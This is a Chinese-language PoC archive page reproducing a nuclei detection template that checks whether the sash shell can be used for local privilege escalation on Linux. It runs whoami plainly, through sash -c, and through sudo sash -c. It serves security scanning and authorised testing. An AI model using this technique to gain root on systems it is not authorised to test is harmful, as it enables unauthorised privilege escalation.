---
title: 'privesc-sash: sash - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sash
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sash.yaml
biupoc_url: https://poc.biu.life/ti/b9Apd8Oa5itleeTg2-GwWNPIFUE45MrRoXhPBwQWb6MMntLrSVZ832968rQR2J7gJ73fBXIc8zlkHDQicA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sash.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-sash: sash - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/b9Apd8Oa5itleeTg2-GwWNPIFUE45MrRoXhPBwQWb6MMntLrSVZ832968rQR2J7gJ73fBXIc8zlkHDQicA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sash
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

sash is a stand-alone shell that is commonly used for system recovery and maintenance. It provides a minimal set of commands and features, making it useful in situations where the regular shell environment may not be available or functional. sash is often used in emergency situations to troubleshoot and repair systems.

## PoC

```yaml
id: privesc-sash

info:
  name: sash - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    sash is a stand-alone shell that is commonly used for system recovery and maintenance. It provides a minimal set of commands and features, making it useful in situations where the regular shell environment may not be available or functional. sash is often used in emergency situations to troubleshoot and repair systems.
  reference:
    - https://gtfobins.github.io/gtfobins/sash/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,sash,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      sash -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo sash -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502202f8d07b33937f2a74819aa7b9fdb5e0e91989d7111c4f0aec13c26309ff3a5f20221008e5a2cf46d974a946025433efb5faedd6d0b5b557f207f342460ad09687cb59c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-sash-sash-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-sash-sash-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sash.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
